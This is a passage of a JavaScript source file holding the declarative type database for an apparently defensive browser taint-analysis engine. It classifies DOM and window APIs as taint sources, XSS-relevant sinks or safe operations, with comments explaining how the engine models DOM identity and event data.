// default-typedb.js — default TypeDB for the browser runtime.
//
// Pure data. Every source / sink / sanitizer / event-type
// decision the engine makes is expressed as a TypeDescriptor on
// a named type. The lookup helpers in `src/typedb.js` apply the
// same generic logic to every entry — there are no hardcoded
// name literals in the engine itself.
//
// Consumers who want to add, remove, or replace types can pass
// a custom `typeDB` via `analyze(input, { typeDB })`. The engine
// treats a custom DB identically to this preset.
//
// This DB was ported verbatim from the original single-file
// engine's `DEFAULT_TYPE_DB` block (~1500 lines of declarative
// data) with no behavioural changes. That DB is the source of
// truth for browser semantics; rewriting it risks losing DOM
// edge cases that took years to surface.
//
// Label vocabulary used below (sources and sink kinds):
//   sources: 'url', 'cookie', 'referrer', 'window.name', 'storage',
//            'network', 'postMessage', 'file', 'dragdrop',
//            'clipboard'
//   sinks:   'html', 'code', 'url', 'navigation', 'css', 'text'
//
// DOM identity (`domIdentity`)
// ---------------------------
// The DOM is a state channel: analyzed code writes
// `el.dataset.token = x` in one handler and reads it back in
// another. To follow that, the engine needs to know when two
// evaluations denote the SAME element. That is a per-API fact,
// so it lives here as data rather than in the engine:
//
//   domIdentity: 'arg:N'    — the call denotes a stable element
//                             keyed by the concrete value of
//                             argument N (`getElementById("out")`).
//                             A non-constant argument yields no
//                             identity.
//   domIdentity: 'singleton'— the property denotes one element
//                             per document (`document.body`).
//   domIdentity: 'derived'  — the property is a sub-object of its
//                             receiver (`el.dataset`), so its
//                             identity is the receiver's identity
//                             plus the property name. Requires the
//                             receiver to have an identity.
//
// Named accessors over that state are declared with
// `domStateRead` / `domStateWrite`, which name the argument
// holding the key and (for writes) the value:
//
//   domStateWrite: { nameArg: 0, valueArg: 1, prefix: 'attr:' }
//   domStateRead:  { nameArg: 0, prefix: 'attr:' }
//
// The `prefix` keeps namespaces apart, so `setAttribute("id", v)`
// cannot be confused with a write to the `id` property.
//
// Inheritance: every HTMLxElement extends HTMLElement which
// extends Element which extends EventTarget. String methods
// live on String. Event subtypes extend Event. Promise.then /
// .catch live on Promise. The chain gives each subtype access
// to its parent's props and methods automatically.

'use strict';

const DEFAULT_TYPE_DB = {
  types: {
    // --- Base types ---
    EventTarget: {
      eventTypes: { '*': 'Event' },
      methods: {
        // addEventListener(event, handler, options?) — the
        // handler (arg 1) is a callback. `callbackArgs: [1]`
        // tells the engine to walk its body interprocedurally
        // at the addEventListener site so any unsafe sinks
        // inside the handler show up on the trace even if the
        // event itself never fires.
        addEventListener: { args: [{}, {}], callbackArgs: [1], callbackEventNameArg: 0 },
        removeEventListener: { args: [{}, {}] },
        dispatchEvent: { args: [{}] },
      },
    },
    Event: {
      extends: 'EventTarget',
      props: {
        // Generic Event has no taint-relevant props; subtypes override.
      },
    },
    // Event types whose source reads carry per-invocation
    // values get `sourceScope: 'call'`. Two `event.data` reads
    // in two different `message` handlers MUST receive distinct
    // SMT symbols — each postMessage delivery is independent.
    // Without this, Z3 would unsoundly correlate the two.
    MessageEvent: {
      extends: 'Event',
      sourceScope: 'call',
      props: {
        data:   { source: 'postMessage', delivery: 'postMessage:data'   },
        origin: { source: 'postMessage', readType: 'String', delivery: 'postMessage:origin' },
      },
    },
    HashChangeEvent: {
      extends: 'Event',
      sourceScope: 'call',
      props: {
        newURL: { source: 'url', readType: 'String', delivery: 'location-href' },
        oldURL: { source: 'url', readType: 'String', delivery: 'location-href' },
      },
    },
    PopStateEvent: {
      extends: 'Event',
      sourceScope: 'call',
      props: {
        state: { source: 'url', delivery: 'history-state' },
      },
    },
    ErrorEvent: {
      extends: 'Event',
      sourceScope: 'call',
      props: {
        message:  { source: 'network', delivery: 'network-response' },
        filename: { source: 'url',     delivery: 'location-href'     },
      },
    },
    StorageEvent: {
      extends: 'Event',
      sourceScope: 'call',
      props: {
        newValue: { source: 'storage', delivery: 'localStorage' },
        oldValue: { source: 'storage', delivery: 'localStorage' },
        url:      { source: 'url',     delivery: 'location-href' },
      },
    },
    DataTransfer: {
      sourceScope: 'call',
      props: {
        files: { source: 'file', delivery: 'file-drop', readType: 'FileList' },
      },
      methods: {
        getData: { source: 'dragdrop', returnType: 'String', delivery: 'file-drop' },
      },
    },
    DragEvent: {
      extends: 'Event',
      sourceScope: 'call',
      props: {
        dataTransfer: { readType: 'DataTransfer' },
      },
    },
    ClipboardData: {
      sourceScope: 'call',
      methods: {
        getData: { source: 'clipboard', returnType: 'String', delivery: 'clipboard-paste' },
      },
    },
    ClipboardEvent: {
      extends: 'Event',
      sourceScope: 'call',
      props: {
        clipboardData: { readType: 'ClipboardData' },
      },
    },
    FileReader: {
      extends: 'EventTarget',
      sourceScope: 'call',
      props: {
        result:       { source: 'file',    delivery: 'file-drop'        },
        response:     { source: 'network', delivery: 'network-response' },
        responseText: { source: 'network', delivery: 'network-response' },
      },
    },
    ProgressEvent: {
      extends: 'Event',
      props: {
        target: { readType: 'FileReader' },
      },
    },

    // --- DOM structural types ---
    Location: {
      // Reading a bare Location binding — e.g. `document.body.
      // innerHTML = window.location` — produces a URL string via
      // the implicit toString() the consumer performs, so the
      // binding itself carries the `url` label. Matches the
      // legacy behaviour of the `'window.location': 'url'` and
      // `'location': …` entries that over-tagged intermediate
      // Location references.
      selfSource: 'url',
      props: {
        search:   { source: 'url', readType: 'String', delivery: 'location-search'   },
        hash:     { source: 'url', readType: 'String', delivery: 'location-fragment' },
        href:     { source: 'url', readType: 'String', sink: 'navigation', exploit: 'url-javascript-scheme', delivery: 'location-href' },
        pathname: { source: 'url', readType: 'String', delivery: 'location-pathname' },
        host:     { source: 'url', readType: 'String', delivery: 'location-href'     },
        hostname: { source: 'url', readType: 'String', delivery: 'location-href'     },
        origin:   { source: 'url', readType: 'String', delivery: 'location-href'     },
        port:     { source: 'url', readType: 'String', delivery: 'location-href'     },
        protocol: { source: 'url', readType: 'String', sink: 'navigation', exploit: 'url-javascript-scheme', delivery: 'location-href' },
      },
      methods: {
        assign:   { args: [{ sink: 'navigation', exploit: 'url-javascript-scheme' }] },
        replace:  { args: [{ sink: 'navigation', exploit: 'url-javascript-scheme' }] },
        reload:   {},
        toString: { source: 'url', returnType: 'String' },
      },
    },
    History: {
      props: {
        length:            { readType: 'Number' },
        scrollRestoration: { readType: 'String' },
        state:             {},
      },
      methods: {
        // The URL changes without a navigation: later `location.*` reads
        // in the same job are not the earlier value.
        pushState:    { invalidatesSource: ['url'] },
        replaceState: { invalidatesSource: ['url'] },
        back:         {},
        forward:      {},
        go:           {},
      },
    },
    NavigationHistoryEntry: {
      extends: 'EventTarget',
      props: {
        url:          { source: 'url', delivery: 'location-href', readType: 'String', nullable: true },
        id:           { readType: 'String' },
        key:          { readType: 'String' },
        index:        { readType: 'Number' },
        sameDocument: { readType: 'Boolean' },
      },
      methods: {
        getState: {},
      },
    },
    NavigationDestination: {
      extends: 'Object',
      props: {
        url:          { source: 'url', delivery: 'location-href', readType: 'String' },
        id:           { readType: 'String', nullable: true },
        key:          { readType: 'String', nullable: true },
        index:        { readType: 'Number' },
        sameDocument: { readType: 'Boolean' },
      },
      methods: {
        getState: {},
      },
    },
    NavigateEvent: {
      extends: 'Event',
      sourceScope: 'call',
      props: {
        destination:     { readType: 'NavigationDestination' },
        navigationType:  { readType: 'String' },
        canIntercept:    { readType: 'Boolean' },
        userInitiated:   { readType: 'Boolean' },
        hashChange:      { readType: 'Boolean' },
        downloadRequest: { readType: 'String', nullable: true },
        formData:        { readType: 'FormData', nullable: true },
        info:            {},
        signal:          { readType: 'AbortSignal' },
      },
      methods: {
        intercept: { args: [{}] },
        scroll:    {},
      },
    },
    NavigationCurrentEntryChangeEvent: {
      extends: 'Event',
      sourceScope: 'call',
      props: {
        from:           { readType: 'NavigationHistoryEntry' },
        navigationType: { readType: 'String', nullable: true },
      },
    },
    Navigation: {
      extends: 'EventTarget',
      eventTypes: {
        navigate:           'NavigateEvent',
        currententrychange: 'NavigationCurrentEntryChangeEvent',
      },
      props: {
        currentEntry: { readType: 'NavigationHistoryEntry', nullable: true },
        canGoBack:    { readType: 'Boolean' },
        canGoForward: { readType: 'Boolean' },
      },
      methods: {
        navigate:           { args: [{ sink: 'navigation', exploit: 'url-javascript-scheme' }] },
        entries:            { returnType: 'Array', innerType: 'NavigationHistoryEntry' },
        back:               {},
        forward:            {},
        traverseTo:         {},
        reload:             {},
        updateCurrentEntry: {},
      },
    },
    Storage: {
      // Reading a bare `localStorage` / `sessionStorage`
      // binding directly yields the `storage` label — matches
      // the legacy TAINT_SOURCES entries for those roots.
      selfSource: 'storage',
      delivery: 'localStorage',
      methods: {
        getItem:    { source: 'storage', returnType: 'String', nullable: true, delivery: 'localStorage' },
        setItem:    { invalidatesSource: ['storage'] },
        removeItem: { invalidatesSource: ['storage'] },
        clear:      { invalidatesSource: ['storage'] },
        key:        { source: 'storage', returnType: 'String', nullable: true, delivery: 'localStorage' },
      },
    },
    SessionStorage: {
      extends: 'Storage',
      selfSource: 'storage',
      delivery: 'sessionStorage',
      methods: {
        getItem:    { source: 'storage', returnType: 'String', nullable: true, delivery: 'sessionStorage' },
        key:        { source: 'storage', returnType: 'String', nullable: true, delivery: 'sessionStorage' },
      },
    },
    Document: {
      extends: 'EventTarget',
      props: {
        URL:         { source: 'url',      readType: 'String', delivery: 'location-href'     },
        documentURI: { source: 'url',      readType: 'String', delivery: 'location-href'     },
        baseURI:     { source: 'url',      readType: 'String', delivery: 'location-href'     },
        cookie:      { source: 'cookie',   readType: 'String', delivery: 'cookie'            },
        referrer:    { source: 'referrer', readType: 'String', delivery: 'referrer'          },
        domain:      { source: 'referrer', readType: 'String', sink: 'origin' },
        title:       { readType: 'String' },
        readyState:  { readType: 'String' },
        characterSet:{ readType: 'String' },
        contentType: { readType: 'String' },
        dir:         { readType: 'String' },
        visibilityState: { readType: 'String' },
        hidden:      { readType: 'Boolean' },
        location:    { readType: 'Location', sink: 'navigation', exploit: 'url-javascript-scheme' },
        body:        { readType: 'HTMLElement', domIdentity: 'singleton' },
        documentElement: { readType: 'HTMLElement', domIdentity: 'singleton' },
        head:        { readType: 'HTMLElement', domIdentity: 'singleton' },
        activeElement: { readType: 'HTMLElement' },
        currentScript: { readType: 'HTMLScriptElement' },
        styleSheets:   { readType: 'StyleSheetList' },
        adoptedStyleSheets: { readType: 'StyleSheetList' },
        implementation: { readType: 'DOMImplementation' },
        forms:         { readType: 'HTMLCollection', innerType: 'HTMLFormElement' },
        links:         { readType: 'HTMLCollection', innerType: 'HTMLAnchorElement' },
        anchors:       { readType: 'HTMLCollection', innerType: 'HTMLAnchorElement' },
        scripts:       { readType: 'HTMLCollection', innerType: 'HTMLScriptElement' },
        images:        { readType: 'HTMLCollection', innerType: 'HTMLImageElement' },
        embeds:        { readType: 'HTMLCollection', innerType: 'HTMLEmbedElement' },
        plugins:       { readType: 'HTMLCollection', innerType: 'HTMLEmbedElement' },
        defaultView:   { readType: 'Window', nullable: true },
      },
      methods: {
        createElement: {
          returnType: { fromArg: 0, map: {}, default: 'HTMLElement' },
          effect: { kind: 'dom-element-create', tagArg: 0 },
        },
        createElementNS: {
          returnType: { fromArg: 1, map: {}, default: 'HTMLElement' },
          effect: { kind: 'dom-element-create', tagArg: 1 },
        },
        createTextNode:    { args: [{}], returnType: 'Node', preservesLabelsFromArg: 0, smtOp: 'identityArg0', effect: { kind: 'dom-text-create', textArg: 0 } },
        createComment:     { args: [{}], returnType: 'Comment', preservesLabelsFromArg: 0 },
        createDocumentFragment: { returnType: 'DocumentFragment' },
        createRange:       { returnType: 'Range' },
        createNodeIterator: { args: [{}, {}, {}], returnType: 'NodeIterator' },
        createTreeWalker:   { args: [{}, {}, {}], returnType: 'TreeWalker' },
        importNode:        { args: [{}, {}], returnType: 'Node' },
        adoptNode:         { args: [{}], returnType: 'Node' },
        getElementById:    { returnType: 'HTMLElement', nullable: true, domIdentity: 'arg:0' },
        getElementsByTagName: { returnType: 'HTMLCollection' },
        getElementsByTagNameNS: { returnType: 'HTMLCollection' },
        getElementsByClassName: { returnType: 'HTMLCollection' },
        getElementsByName: { returnType: 'NodeList' },
        querySelector:     { returnType: 'HTMLElement', nullable: true, domIdentity: 'arg:0' },
        querySelectorAll:  { returnType: 'NodeList' },
        parseHTMLUnsafe:   { args: [{ sink: 'html', exploit: 'html-innerHTML' }], returnType: 'Document' },
        execCommand: {
          args: [{
            sinkIfArgEquals: {
              arg: 2,
              values: {
                inserthtml: { sink: 'html', severity: 'high', exploit: 'html-innerHTML' },
              },
            },
          }, {}, {}],
        },
        // document.write / writeln: streaming parser DOES execute
        // script tags in the written chunk — different exec
        // context from innerHTML.
        write: {
          args: [{ sink: 'html', exploit: 'html-document-write' }],
          restSink: { sink: 'html', exploit: 'html-document-write' },
          effect: { kind: 'html-write', method: 'document.write', htmlArg: 0, newline: false, inlineHtml: true },
        },
        writeln: {
          args: [{ sink: 'html', exploit: 'html-document-write' }],
          restSink: { sink: 'html', exploit: 'html-document-write' },
          effect: { kind: 'html-write', method: 'document.writeln', htmlArg: 0, newline: true, inlineHtml: true },
        },
      },
    },
    CSSStyleSheet: {
      methods: {
        insertRule:  { args: [{ sink: 'css', severity: 'medium', exploit: 'css-injection' }, {}], effect: { kind: 'css-rule-write', cssTextArg: 0 } },
        replace:     { args: [{ sink: 'css', severity: 'medium', exploit: 'css-injection' }], returnType: 'Promise', innerType: 'CSSStyleSheet', effect: { kind: 'css-rule-write', cssTextArg: 0 } },
        replaceSync: { args: [{ sink: 'css', severity: 'medium', exploit: 'css-injection' }], effect: { kind: 'css-rule-write', cssTextArg: 0 } },
      },
    },
    GlobalCSSStyleSheetCtor: {
      construct: { returnType: 'CSSStyleSheet' },
    },
    StyleSheetList: {
      iteratesType: 'CSSStyleSheet',
      props: {
        length: { readType: 'Number' },
      },
      methods: {
        item: { returnType: 'CSSStyleSheet' },
      },
    },
    DOMImplementation: {
      methods: {
        createHTMLDocument: { returnType: 'Document' },
        createDocument:     { returnType: 'Document' },
        createDocumentType: { returnType: 'Node' },
      },
    },
    NodeIterator: {
      props: {
        root:                       { readType: 'Node' },
        referenceNode:              { readType: 'Node' },
        whatToShow:                 { readType: 'Number' },
        pointerBeforeReferenceNode: { readType: 'Boolean' },
      },
      methods: {
        nextNode:     { returnType: 'Node', nullable: true },
        previousNode: { returnType: 'Node', nullable: true },
        detach:       {},
      },
    },
    TreeWalker: {
      props: {
        root:        { readType: 'Node' },
        currentNode: { readType: 'Node' },
        whatToShow:  { readType: 'Number' },
      },
      methods: {
        parentNode:      { returnType: 'Node', nullable: true },
        firstChild:      { returnType: 'Node', nullable: true },
        lastChild:       { returnType: 'Node', nullable: true },
        previousSibling: { returnType: 'Node', nullable: true },
        nextSibling:     { returnType: 'Node', nullable: true },
        previousNode:    { returnType: 'Node', nullable: true },
        nextNode:        { returnType: 'Node', nullable: true },
      },
    },
    Attr: {
      extends: 'Node',
      props: {
        name:         { readType: 'String' },
        localName:    { readType: 'String' },
        prefix:       { readType: 'String', nullable: true },
        namespaceURI: { readType: 'String', nullable: true },
        value:        { readType: 'String' },
        ownerElement: { readType: 'Element', nullable: true },
        specified:    { readType: 'Boolean' },
      },
    },
    NamedNodeMap: {
      iteratesType: 'Attr',
      props: {
        length: { readType: 'Number' },
      },
      methods: {
        item:              { args: [{}], returnType: 'Attr', nullable: true },
        getNamedItem:      { args: [{}], returnType: 'Attr', nullable: true },
        getNamedItemNS:    { args: [{}, {}], returnType: 'Attr', nullable: true },
        setNamedItem:      { args: [{}], returnType: 'Attr', nullable: true },
        setNamedItemNS:    { args: [{}], returnType: 'Attr', nullable: true },
        removeNamedItem:   { args: [{}], returnType: 'Attr' },
        removeNamedItemNS: { args: [{}, {}], returnType: 'Attr' },
      },
    },
    GlobalDocumentCtor: {
      builtinName: 'Document',
      prototypeName: 'Document',
      methods: {
        parseHTMLUnsafe: { args: [{ sink: 'html', exploit: 'html-innerHTML' }], returnType: 'Document' },
      },
    },
    Range: {
      methods: {
        createContextualFragment: {
          args: [{ sink: 'html', exploit: 'html-innerHTML' }],
          returnType: 'DocumentFragment',
          effect: { kind: 'html-write', method: 'createContextualFragment', htmlArg: 0, inlineHtml: false },
        },
      },
    },
    DOMParser: {
      methods: {
        parseFromString: { args: [{ sink: 'html', exploit: 'html-innerHTML' }, {}], returnType: 'Document' },
      },
    },
    GlobalDOMParserCtor: {
      construct: { returnType: 'DOMParser' },
    },
    Clipboard: {
      methods: {
        readText: { returnType: 'Promise', innerType: 'String', source: 'clipboard', delivery: 'clipboard-paste' },
        read:     { returnType: 'Promise', source: 'clipboard', delivery: 'clipboard-paste' },
        writeText: { args: [{}], returnType: 'Promise' },
      },
    },
    Navigator: {
      props: {
        userAgent:     { readType: 'String' },
        language:      { readType: 'String' },
        platform:      { readType: 'String' },
        serviceWorker: { readType: 'ServiceWorkerContainer' },
        clipboard:     { readType: 'Clipboard' },
      },
      methods: {
        sendBeacon: {
          args: [{}, {}],
          effect: { kind: 'network-request', transport: 'Beacon', urlArg: 0, bodyArg: 1 },
        },
      },
    },
    ServiceWorkerContainer: {
      extends: 'EventTarget',
      methods: {
        register: {
          args: [{ sink: 'url', severity: 'high', exploit: 'url-script' }, {}],
          returnType: 'Promise',
          effect: { kind: 'resource-load', resourceType: 'worker', urlArg: 0 },
        },
      },
    },
    Window: {
      extends: 'EventTarget',
      props: {
        location:       { readType: 'Location', sink: 'navigation', exploit: 'url-javascript-scheme' },
        origin:         { source: 'url', readType: 'String', delivery: 'location-href' },
        name:           { source: 'window.name', readType: 'String', delivery: 'window-name' },
        document:       { readType: 'Document' },
        navigator:      { readType: 'Navigator' },
        console:        { readType: 'Console' },
        history:        { readType: 'History' },
        navigation:     { readType: 'Navigation' },
        trustedTypes:   { readType: 'TrustedTypePolicyFactory' },
        localStorage:   { readType: 'Storage' },
        sessionStorage: { readType: 'SessionStorage' },
        cookieStore:    { readType: 'CookieStore' },
        top:            { readType: 'Window' },
        parent:         { readType: 'Window' },
        opener:         { readType: 'Window' },
        self:           { readType: 'Window' },
        frames:         { readType: 'Window' },
        globalThis:     { readType: 'Window' },
        fetch:          { readType: 'GlobalFetch' },
        Request:        { readType: 'GlobalRequestCtor' },
        Response:       { readType: 'GlobalResponseCtor' },
        Headers:        { readType: 'GlobalHeadersCtor' },
        FormData:       { readType: 'GlobalFormDataCtor' },
        URL:            { readType: 'GlobalURLCtor' },
        URLSearchParams:{ readType: 'GlobalURLSearchParamsCtor' },
        URLPattern:     { readType: 'GlobalURLPatternCtor' },
        Blob:           { readType: 'GlobalBlobCtor' },
        File:           { readType: 'GlobalFileCtor' },
        ReadableStream: { readType: 'GlobalReadableStreamCtor' },
        WritableStream: { readType: 'GlobalWritableStreamCtor' },
        TransformStream:{ readType: 'GlobalTransformStreamCtor' },
        TextEncoder:    { readType: 'GlobalTextEncoderCtor' },
        TextDecoder:    { readType: 'GlobalTextDecoderCtor' },
        TextEncoderStream:   { readType: 'GlobalTextEncoderStreamCtor' },
        TextDecoderStream:   { readType: 'GlobalTextDecoderStreamCtor' },
        CompressionStream:   { readType: 'GlobalCompressionStreamCtor' },
        DecompressionStream: { readType: 'GlobalDecompressionStreamCtor' },
        AbortController:{ readType: 'GlobalAbortControllerCtor' },
        AbortSignal:    { readType: 'GlobalAbortSignalCtor' },
        WebSocket:      { readType: 'GlobalWebSocketCtor' },
        EventSource:    { readType: 'GlobalEventSourceCtor' },
        WebTransport:   { readType: 'GlobalWebTransportCtor' },
        Worker:         { readType: 'GlobalWorkerCtor' },
        SharedWorker:   { readType: 'GlobalSharedWorkerCtor' },
        XMLHttpRequest: { readType: 'GlobalXMLHttpRequestCtor' },
        DOMParser:      { readType: 'GlobalDOMParserCtor' },
        CSSStyleSheet:  { readType: 'GlobalCSSStyleSheetCtor' },
        CSS:            { readType: 'GlobalCSS' },
        WebAssembly:    { readType: 'GlobalWebAssembly' },
        FontFace:       { readType: 'GlobalFontFaceCtor' },
        Image:          { readType: 'GlobalImageCtor' },
        Audio:          { readType: 'GlobalAudioCtor' },
        AudioContext:   { readType: 'GlobalAudioContextCtor' },
        EventTarget:    { readType: 'GlobalEventTargetCtor' },
        Window:         { readType: 'GlobalWindowCtor' },
        Document:       { readType: 'GlobalDocumentCtor' },
        DocumentFragment:  { readType: 'GlobalDocumentFragmentCtor' },
        Node:           { readType: 'GlobalNodeCtor' },
        Element:        { readType: 'GlobalElementCtor' },
        HTMLElement:    { readType: 'GlobalHTMLElementCtor' },
        HTMLIFrameElement: { readType: 'GlobalHTMLIFrameElementCtor' },
        HTMLCanvasElement: { readType: 'GlobalHTMLCanvasElementCtor' },
        HTMLScriptElement: { readType: 'GlobalHTMLScriptElementCtor' },
        HTMLAnchorElement: { readType: 'GlobalHTMLAnchorElementCtor' },
        HTMLImageElement:  { readType: 'GlobalHTMLImageElementCtor' },
        Uint8Array:     { readType: 'GlobalUint8ArrayCtor' },
        ArrayBuffer:    { readType: 'GlobalArrayBufferCtor' },
        DataView:       { readType: 'GlobalDataViewCtor' },
        Symbol:         { readType: 'GlobalSymbolCtor' },
        Promise:        { readType: 'GlobalPromiseCtor' },
        Object:         { readType: 'GlobalObjectCtor' },
        Array:          { readType: 'GlobalArrayCtor' },
        Function:       { readType: 'GlobalFunctionCtor' },
        String:         { readType: 'GlobalStringCtor' },
        Number:         { readType: 'GlobalNumber' },
        Boolean:        { readType: 'GlobalBoolean' },
        Math:           { readType: 'GlobalMath' },
        JSON:           { readType: 'GlobalJSON' },
        Intl:           { readType: 'GlobalIntl' },
        RegExp:         { readType: 'GlobalRegExpCtor' },
        Date:           { readType: 'GlobalDateCtor' },
        Error:          { readType: 'GlobalErrorCtor' },
        Map:            { readType: 'GlobalMapCtor' },
        Set:            { readType: 'GlobalSetCtor' },
        WeakMap:        { readType: 'GlobalWeakMapCtor' },
        WeakSet:        { readType: 'GlobalWeakSetCtor' },
        Proxy:          { readType: 'GlobalProxyCtor' },
        Reflect:        { readType: 'GlobalReflect' },
        btoa:           { readType: 'GlobalBtoa' },
        atob:           { readType: 'GlobalAtob' },
        encodeURIComponent: { readType: 'GlobalEncodeURIComponent' },
        decodeURIComponent: { readType: 'GlobalDecodeURIComponent' },
        encodeURI:      { readType: 'GlobalEncodeURI' },
        decodeURI:      { readType: 'GlobalDecodeURI' },
      },
      methods: {
        eval: {
          args: [{ sink: 'code', severity: 'high', exploit: 'js-expression' }],
          effect: { kind: 'code-eval', form: 'eval', codeArg: 0 },
        },
        Function: {
          args: [{ sink: 'code', severity: 'high', exploit: 'js-expression' }],
          restSink: { sink: 'code', severity: 'high', exploit: 'js-expression' },
          effect: { kind: 'code-eval', form: 'function-ctor' },
        },
        open: { args: [{ sink: 'navigation', severity: 'medium', exploit: 'url-javascript-scheme' }], returnType: 'Window' },
        postMessage: {},
        importScripts: {
          args: [{ sink: 'url', severity: 'high', exploit: 'url-script' }],
          restSink: { sink: 'url', severity: 'high', exploit: 'url-script' },
          effect: { kind: 'resource-load', resourceType: 'script', allArgs: true },
        },
        // setTimeout / setInterval: arg 0 is either a string
        // (code sink — unsafe-eval path) OR a callback
        // function. The callback variant needs interprocedural
        // walking so any sink inside the timer body shows up.
        setTimeout: {
          args: [{ sink: 'code', exploit: 'js-expression' }],
          callbackArgs: [0],
          callbackExtraArgsFrom: 2,
          effect: { kind: 'code-eval', form: 'timer', timerName: 'setTimeout', codeArg: 0 },
        },
        setInterval: {
          args: [{ sink: 'code', exploit: 'js-expression' }],
          callbackArgs: [0],
          callbackExtraArgsFrom: 2,
          effect: { kind: 'code-eval', form: 'timer', timerName: 'setInterval', codeArg: 0 },
        },
        clearTimeout:  {},
        clearInterval: {},
        queueMicrotask: { args: [{}], callbackArgs: [0] },
        requestAnimationFrame: { args: [{}], callbackArgs: [0] },
        requestIdleCallback:   { args: [{}], callbackArgs: [0] },
      },
    },

    // --- Element hierarchy ---
    Node: {
      extends: 'EventTarget',
      props: {
        // Baseline safe read/write. Subtypes (HTMLScriptElement,
        // HTMLStyleElement) override with stronger sinks. Carrying
        // sink:'text' here means unknown-tag writes resolve to the
        // safe baseline rather than scanning every subtype.
        textContent:     { sink: 'text', severity: 'safe' },
        nodeName:        { readType: 'String' },
        nodeType:        { readType: 'Number' },
        nodeValue:       { readType: 'String', nullable: true },
        ownerDocument:   { readType: 'Document' },
        parentElement:   { readType: 'HTMLElement', nullable: true },
        parentNode:      { readType: 'Node', nullable: true },
        firstChild:      { readType: 'Node', nullable: true },
        lastChild:       { readType: 'Node', nullable: true },
        nextSibling:     { readType: 'Node', nullable: true },
        previousSibling: { readType: 'Node', nullable: true },
        childNodes:      { readType: 'NodeList' },
      },
      methods: {
        appendChild:  { args: [{}], returnType: 'Node' },
        insertBefore: { args: [{}, {}], returnType: 'Node' },
        removeChild:  { args: [{}], returnType: 'Node' },
        replaceChild: { args: [{}, {}], returnType: 'Node' },
        cloneNode:    { args: [{}], returnType: 'Node' },
        contains:     { args: [{}], returnType: 'Boolean' },
        hasChildNodes: { returnType: 'Boolean' },
        isSameNode:   { args: [{}], returnType: 'Boolean' },
        isEqualNode:  { args: [{}], returnType: 'Boolean' },
        compareDocumentPosition: { args: [{}], returnType: 'Number' },
        normalize:    {},
      },
    },
    DocumentFragment: {
      extends: 'Node',
      props: {
        children:          { readType: 'HTMLCollection' },
        firstElementChild: { readType: 'HTMLElement', nullable: true },
        lastElementChild:  { readType: 'HTMLElement', nullable: true },
        childElementCount: { readType: 'Number' },
      },
      methods: {
        getElementById:   { returnType: 'HTMLElement', nullable: true, domIdentity: 'arg:0' },
        querySelector:    { returnType: 'HTMLElement', nullable: true, domIdentity: 'arg:0' },
        querySelectorAll: { returnType: 'NodeList' },
      },
    },
    ShadowRoot: {
      extends: 'DocumentFragment',
      props: {
        innerHTML: { sink: 'html', exploit: 'html-innerHTML' },
        host:      { readType: 'HTMLElement' },
        styleSheets:        { readType: 'StyleSheetList' },
        adoptedStyleSheets: { readType: 'StyleSheetList' },
      },
      methods: {
        setHTMLUnsafe: {
          args: [{ sink: 'html', exploit: 'html-innerHTML' }],
          effect: { kind: 'html-write', method: 'setHTMLUnsafe', htmlArg: 0, inlineHtml: true },
        },
        getElementById:   { returnType: 'HTMLElement', nullable: true, domIdentity: 'arg:0' },
        querySelector:    { returnType: 'HTMLElement', nullable: true, domIdentity: 'arg:0' },
        querySelectorAll: { returnType: 'NodeList' },
      },
    },
    CSSStyleDeclaration: {
      props: {
        cssText: { sink: 'css', severity: 'medium', exploit: 'css-injection' },
      },
      methods: {
        setProperty: { args: [{}, { sink: 'css', severity: 'low', exploit: 'css-injection' }] },
      },
    },
    Element: {
      extends: 'Node',
      props: {
        // innerHTML / outerHTML: HTML5 parser spec says
        // <script> tags injected here DO NOT execute. We use
        // the 'html-innerHTML' exploit context whose attempts
        // are event-handler shapes (img onerror, svg onload).
        innerHTML: { sink: 'html', exploit: 'html-innerHTML' },
        outerHTML: { sink: 'html', exploit: 'html-innerHTML' },
        // `dataset` is the canonical DOM state channel: code
        // stashes a value on an element in one handler and reads
        // it back in another. Its identity is derived from the
        // element's, so `getElementById("o").dataset` denotes the
        // same map on every evaluation.
        dataset:    { readType: 'DOMStringMap', domIdentity: 'derived' },
        attributes: { readType: 'NamedNodeMap' },
        namespaceURI: { readType: 'String', nullable: true },
        prefix:     { readType: 'String', nullable: true },
        tagName:    { readType: 'String' },
        localName:  { readType: 'String' },
        shadowRoot: { readType: 'ShadowRoot' },
        style:      { readType: 'CSSStyleDeclaration' },
        firstElementChild:      { readType: 'HTMLElement', nullable: true },
        lastElementChild:       { readType: 'HTMLElement', nullable: true },
        nextElementSibling:     { readType: 'HTMLElement', nullable: true },
        previousElementSibling: { readType: 'HTMLElement', nullable: true },
      },
      methods: {
        insertAdjacentHTML: {
          args: [{}, { sink: 'html', exploit: 'html-innerHTML' }],
          effect: { kind: 'html-write', method: 'insertAdjacentHTML', positionArg: 0, htmlArg: 1, inlineHtml: true },
        },
        setHTMLUnsafe: {
          args: [{ sink: 'html', exploit: 'html-innerHTML' }],
          effect: { kind: 'html-write', method: 'setHTMLUnsafe', htmlArg: 0, inlineHtml: true },
        },
        attachShadow:       { args: [{}], returnType: 'ShadowRoot' },
        setAttribute: {
          // arg[0] is the attribute name, arg[1] is its value. The
          // per-attr sink classification lives on db.attrSinks so
          // it's reusable from both the call-site sinkIfArgEquals
          // handler AND the checkSinkSetAttribute (direct attr
          // write) code path. The sinkIfArgEquals.values object is
          // wired to db.attrSinks at DB finalisation time below,
          // so there's one source of truth.
          args: [{ sinkIfArgEquals: { arg: 1, values: null } }, {}],
          domStateWrite: { nameArg: 0, valueArg: 1, prefix: 'attr:' },
          effect: { kind: 'dom-attr-write', ns: false, attrArg: 0, valueArg: 1 },
        },
        setAttributeNS: {
          args: [{}, { sinkIfArgEquals: { arg: 2, values: null } }, {}],
          domStateWrite: { nameArg: 1, valueArg: 2, prefix: 'attr:' },
          effect: { kind: 'dom-attr-write', ns: true, attrArg: 1, valueArg: 2 },
        },
        removeAttribute:   { args: [{}], domStateDelete: { nameArg: 0, prefix: 'attr:' } },
        removeAttributeNS: { args: [{}, {}], domStateDelete: { nameArg: 1, prefix: 'attr:' } },
        getAttribute:    {
          args: [{}], returnType: 'String', nullable: true,
          // Attributes are DOM state: a value written by
          // analyzed code via setAttribute is read back here
          // exactly, instead of degrading to an opaque
          // `dom-state` read.
          domStateRead: { nameArg: 0, prefix: 'attr:' },
        },
        getAttributeNS: {
          args: [{}, {}], returnType: 'String', nullable: true,
          domStateRead: { nameArg: 1, prefix: 'attr:' },
        },
        // DOM queries on an element return NodeList /
        // HTMLCollection — same typed-iterable semantics as
        // the Document-level equivalents.
        querySelector:     { returnType: 'HTMLElement', nullable: true, domIdentity: 'arg:0' },
        querySelectorAll:  { returnType: 'NodeList' },
